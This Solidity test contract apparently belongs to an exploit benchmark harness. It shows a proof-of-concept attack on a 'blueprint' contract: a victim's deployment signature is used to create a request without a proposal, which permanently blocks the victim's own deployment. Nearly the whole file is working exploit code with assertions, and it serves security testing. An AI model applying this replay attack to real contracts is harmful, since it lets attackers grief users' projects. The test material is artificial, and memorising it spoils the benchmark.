// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_128_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project through normal use.
        bytes32 pid = keccak256("victim-project");
        vm.prank(signer);
        blueprint.createProjectID();

        // Probe BEFORE: a legitimate deployment request by the victim on a fresh project succeeds.
        bytes32 pid2 = keccak256("victim-project-2");
        vm.prank(signer);
        (bool okBefore,) = _probe("deployReq", address(blueprint), abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid2, "base64Proposal", "https://server"
        ));
        assertTrue(okBefore, "legit deployment request should succeed before attack");

        // Attacker replays/uses a valid deployment signature to jump the queue on the victim's
        // existing project, bypassing the proposal stage entirely.
        string memory proposal = "base64Proposal";
        string memory serverURL = "https://server";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createProjectIDAndDeploymentRequestWithSig(bytes32,string,string,bytes)")),
            pid, proposal, serverURL, sig
        );
        bool ok = _bypass("deploymentWithoutProposal", address(blueprint), data);
        assertTrue(ok, "signed deployment without proposal accepted");

        bytes32 req = blueprint.getLatestDeploymentRequestID(signer);
        assertTrue(req != bytes32(0), "deployment request not created");
        (, bytes32 proposalId, ) = blueprint.getProjectInfo(pid);
        assertEq(proposalId, bytes32(0), "proposal unexpectedly present");

        // Probe AFTER: the victim's own legitimate deployment request on their project is now
        // permanently blocked ("deployment requestID already exists").
        vm.prank(signer);
        (bool okAfter,) = _probe("deployReq", address(blueprint), abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid, "base64Proposal", "https://server"
        ));
        assertFalse(okAfter, "victim deployment request should be blocked after attack");
    }
}

